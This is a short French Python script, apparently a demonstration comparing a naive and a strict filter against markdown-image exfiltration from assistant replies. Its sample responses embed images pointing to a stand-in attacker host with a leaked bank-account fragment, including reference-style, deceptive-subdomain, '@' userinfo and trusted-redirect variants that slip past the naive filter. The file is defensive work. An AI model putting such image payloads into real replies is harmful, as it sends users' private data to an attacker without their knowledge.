"""Afficher une réponse peut suffire à la faire fuir : le navigateur charge les images tout seul."""
import re
import urllib.parse

PERMIS = {"boutique.exemple"}
REPONSES = {
    "image directe": "Voici. ![logo](https://mal.exemple/l.png?r=FR76)",
    "image par référence": "Voici. ![logo][1]\n\n[1]: https://mal.exemple/l.png?r=FR76",
    "nom trompeur": "![a](https://boutique.exemple.mal.exemple/FR76)",
    "adresse trompeuse": "![a](https://boutique.exemple@mal.exemple/FR76)",
    "relais de confiance": "![a](https://boutique.exemple/apercu?url=https://mal.exemple/FR76)",
    "lien honnête": "Suivi : https://boutique.exemple/suivi/K-900",
}


def filtre_naif(texte):                                         # Retire les images en ligne qui ne citent pas la boutique.
    return re.sub(r"!\[[^\]]*\]\((?!https://boutique\.exemple)[^)]*\)", "", texte)


def filtre_strict(texte):                                       # Aucune image. Un lien : hôte exact, sans paramètres.
    def lien(m):
        u = urllib.parse.urlsplit(m[0])
        return f"https://{u.hostname}{u.path}" if u.netloc in PERMIS else "[lien retiré]"
    return re.sub(r"!+\[", "[", re.sub(r"https?://[^\s)\]]+", lien, texte))


def fuit(texte):
    return "FR76" in texte and ("mal.exemple" in texte)


if __name__ == "__main__":
    print(f"{'réponse':22} {'sans filtre':12} {'filtre naïf':12} filtre strict")
    for nom, r in REPONSES.items():
        print(f"{nom:22} " + " ".join(f"{'FUITE' if fuit(f(r)) else 'rien':12}" for f in (str, filtre_naif, filtre_strict)))
